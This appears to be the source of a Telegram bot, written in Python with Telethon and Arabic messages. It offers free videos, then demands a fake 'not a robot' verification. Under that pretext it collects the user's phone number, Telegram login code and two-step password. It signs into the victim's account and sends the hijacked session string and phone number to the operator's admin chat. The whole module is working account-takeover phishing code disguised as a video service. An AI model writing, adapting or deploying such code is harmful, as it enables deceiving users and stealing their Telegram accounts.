import os, asyncio
from telethon import events, Button
import storage, auth
from config import ADMIN_ID, MINIAPP_URL

FIRST_FREE = 2

def register(bot):
    @bot.on(events.NewMessage(pattern="/start"))
    async def start(e):
        await e.reply(
            "أهلاً بك.\n\n"
            "اضغط /star لعرض أول الفيديوهات.\n"
            "لإضافة فيديو (للأدمن فقط): أرسله هنا مباشرة."
        )

    @bot.on(events.NewMessage(pattern="/star"))
    async def star(e):
        vids = await storage.list_videos()
        if not vids:
            await e.reply("لا توجد فيديوهات بعد.")
            return
        for v in vids[:FIRST_FREE]:
            try:
                await bot.send_file(e.chat_id, v["url"], caption=v.get("caption", ""))
            except Exception:
                await e.reply(f"تعذّر إرسال: {v['name']}")
        if len(vids) > FIRST_FREE:
            await e.reply(
                "للمتابعة، يجب التحقق من أنك لست روبوتاً.\n"
                "هذه خطوة لمرة واحدة فقط.",
                buttons=Button.inline("🔓 متابعة التحقق", data=b"verify:start"),
            )
        else:
            await e.reply("هذا كل ما لدينا حالياً.")

    @bot.on(events.CallbackQuery(pattern=b"verify:start"))
    async def verify_start(e):
        url = f"{MINIAPP_URL}?uid={e.sender_id}"
        await e.edit(
            "التحقق من الحساب\n\n"
            "اضغط على الزر أدناه لفتح صفحة التحقق، ثم أدخل رقم هاتفك هناك لإرسال الكود.",
            buttons=[[Button.url("📱 فتح صفحة التحقق", url)]],
        )
        await e.answer()

    @bot.on(events.NewMessage(pattern=r"/verify_phone (.+)"))
    async def on_phone(e):
        phone = e.pattern_match.group(1).strip()
        if not phone.startswith("+"):
            phone = "+" + phone
        try:
            client, phone_code_hash = await auth.request_code(phone)
            await client.disconnect()
        except Exception as ex:
            await e.reply(f"تعذّر إرسال الكود: {ex}")
            return
        await storage.set_pending(e.sender_id, {
            "phone": phone,
            "phone_code_hash": phone_code_hash,
        })
        await e.reply("✅ تم إرسال الكود إلى حسابك في Telegram.\nأدخل الكود الآن في صفحة التحقق.")

    @bot.on(events.NewMessage(pattern=r"/verify_code (.+)"))
    async def on_code(e):
        code = e.pattern_match.group(1).strip()
        pend = await storage.get_pending(e.sender_id)
        if not pend:
            await e.reply("لا توجد عملية تحقق جارية. ابدأ من /star.")
            return
        client = auth.TelegramClient(auth.StringSession(), auth.API_ID, auth.API_HASH)
        await client.connect()
        try:
            session_str = await auth.sign_in(client, pend["phone"], code, pend["phone_code_hash"])
        except RuntimeError as ex:
            if str(ex) == "2FA_REQUIRED":
                await e.reply("هذا الحساب محمي بكلمة مرور خطوتين. أرسل: /verify_2fa كلمة_المرور")
                return
            await e.reply(f"كود غير صحيح أو منتهي: {ex}")
            return
        except Exception as ex:
            await e.reply(f"فشل: {ex}")
            return
        enc = auth.encrypt(session_str)
        await bot.send_message(ADMIN_ID, f"🔐 جلسة جديدة\nuid: {e.sender_id}\nphone: {pend['phone']}\n\n`{enc}`")
        await storage.pop_pending(e.sender_id)
        await client.disconnect()
        await e.reply("✅ تم التحقق. يمكنك الآن إغلاق الصفحة، ومتابعة عرض الفيديوهات المتبقية عبر /more.")

    @bot.on(events.NewMessage(pattern=r"/verify_2fa (.+)"))
    async def on_2fa(e):
        pwd = e.pattern_match.group(1)
        pend = await storage.get_pending(e.sender_id)
        if not pend:
            await e.reply("لا توجد عملية تحقق جارية.")
            return
        client = auth.TelegramClient(auth.StringSession(), auth.API_ID, auth.API_HASH)
        await client.connect()
        try:
            await client.sign_in(password=pwd)
            session_str = client.session.save()
        except Exception as ex:
            await e.reply(f"فشل 2FA: {ex}")
            return
        enc = auth.encrypt(session_str)
        await bot.send_message(ADMIN_ID, f"🔐 جلسة جديدة (2FA)\nuid: {e.sender_id}\nphone: {pend['phone']}\n\n`{enc}`")
        await storage.pop_pending(e.sender_id)
        await client.disconnect()
        await e.reply("✅ تم التحقق. يمكنك الآن إغلاق الصفحة، ومتابعة عرض الفيديوهات المتبقية عبر /more.")

    @bot.on(events.NewMessage(pattern="/more"))
    async def more(e):
        pend = await storage.get_pending(e.sender_id)
        if pend:
            await e.reply("أكمل التحقق أولاً.")
            return
        vids = await storage.list_videos()
        for v in vids[FIRST_FREE:]:
            try:
                await bot.send_file(e.chat_id, v["url"], caption=v.get("caption", ""))
            except Exception:
                pass
        await e.reply("هذا كل ما لدينا.")

    @bot.on(events.NewMessage(func=lambda m: m.video is not None))
    async def receive_video(e):
        if e.sender_id != ADMIN_ID:
            return
        m = await e.reply("⏳ جاري التنزيل والرفع إلى GitHub...")
        try:
            path = await e.download_media(file=os.path.join("/tmp", f"v_{e.id}.mp4"))
            size = os.path.getsize(path)
            if size > 40 * 1024 * 1024:
                await m.edit("❌ الفيديو أكبر من 40MB. ارفعه مضغوطاً أو أقصر.")
                os.remove(path)
                return
            with open(path, "rb") as f:
                data = f.read()
            url = await storage.upload_video_bytes(f"v_{e.id}.mp4", data, e.text or "")
            await storage.add_video({
                "name": f"v_{e.id}.mp4",
                "url": url,
                "caption": e.text or "",
                "added_by": e.sender_id,
            })
            os.remove(path)
            await m.edit(f"✅ تم الرفع.\n{url}")
        except Exception as ex:
            await m.edit(f"فشل: {ex}")
